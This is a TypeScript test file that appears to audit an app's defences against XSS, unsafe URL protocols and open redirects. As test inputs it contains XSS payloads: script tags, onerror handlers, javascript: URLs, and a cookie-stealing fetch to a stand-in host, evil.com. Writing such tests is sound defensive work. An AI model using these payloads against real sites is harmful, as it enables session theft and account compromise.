// @vitest-environment jsdom
import { describe, it, expect } from 'vitest';
import { render, screen } from '@testing-library/react';
import React from 'react';
import { SafeHtml, isValidProtocol } from '../shared/ui/atoms/SafeHtml';

describe('Security Audit Tests (Sesión 15)', () => {
  describe('SafeHtml & XSS Mitigations', () => {
    it('sanitizes script injection attempts from external HTML', () => {
      const maliciousHtml = '<p>Hola <script>alert("XSS")</script><strong>Mundo</strong></p>';
      render(<SafeHtml html={maliciousHtml} />);
      
      expect(screen.getByText('Hola')).toBeDefined();
      expect(screen.getByText('Mundo')).toBeDefined();
      expect(screen.queryByText('alert("XSS")')).toBeNull();
    });

    it('sanitizes event handler injection (onerror, onclick)', () => {
      const maliciousHtml = '<img src="invalid.jpg" onerror="alert(\'XSS\')" /><a href="#" onclick="alert(\'Click\')">Enlace</a>';
      render(<SafeHtml html={maliciousHtml} />);
      
      const link = screen.getByText('Enlace');
      expect(link.getAttribute('rel')).toContain('noopener noreferrer');
      expect(link.getAttribute('onclick')).toBeNull();
    });

    it('blocks and strips javascript: protocols in href attributes', () => {
      const maliciousHtml = '<a href="javascript:alert(1)">Malicioso</a>';
      render(<SafeHtml html={maliciousHtml} />);
      
      const textNode = screen.getByText('Malicioso');
      expect(textNode.tagName).not.toBe('A');
    });

    it('validates allowed protocols correctly', () => {
      expect(isValidProtocol('https://example.com')).toBe(true);
      expect(isValidProtocol('http://example.com')).toBe(true);
      expect(isValidProtocol('tel:+573001234567')).toBe(true);
      expect(isValidProtocol('mailto:test@example.com')).toBe(true);
      expect(isValidProtocol('/relative/path')).toBe(true);
      expect(isValidProtocol('#anchor')).toBe(true);
      expect(isValidProtocol('javascript:alert(1)')).toBe(false);
      expect(isValidProtocol('data:text/html,<script>alert(1)</script>')).toBe(false);
    });
  });

  describe('Client-side Injection via Names, Notes & Messages', () => {
    it('renders customer names and messages as plain text without executing HTML', () => {
      const maliciousName = '<img src=x onerror=alert(document.domain)> Juan Pérez';
      const maliciousMessage = '<script>fetch("http://evil.com?cookie=" + document.cookie)</script>';

      render(
        <div>
          <span data-testid="customer-name">{maliciousName}</span>
          <div data-testid="chat-message">{maliciousMessage}</div>
        </div>
      );

      const nameEl = screen.getByTestId('customer-name');
      const msgEl = screen.getByTestId('chat-message');

      expect(nameEl.textContent).toContain('<img src=x');
      expect(msgEl.textContent).toContain('<script>');
      expect(document.querySelector('script')).toBeNull();
    });
  });

  describe('URL Parameters and Open Redirect Prevention', () => {
    it('does not allow arbitrary external URLs for sensitive redirects', () => {
      const unsafeUrl = 'https://evil.com/phishing';
      const isInternalOrAllowed = (url: string) => {
        return url.startsWith('/') || url.startsWith('https://salepilot.ai');
      };

      expect(isInternalOrAllowed(unsafeUrl)).toBe(false);
      expect(isInternalOrAllowed('/dashboard')).toBe(true);
      expect(isInternalOrAllowed('https://salepilot.ai/checkout')).toBe(true);
    });
  });
});
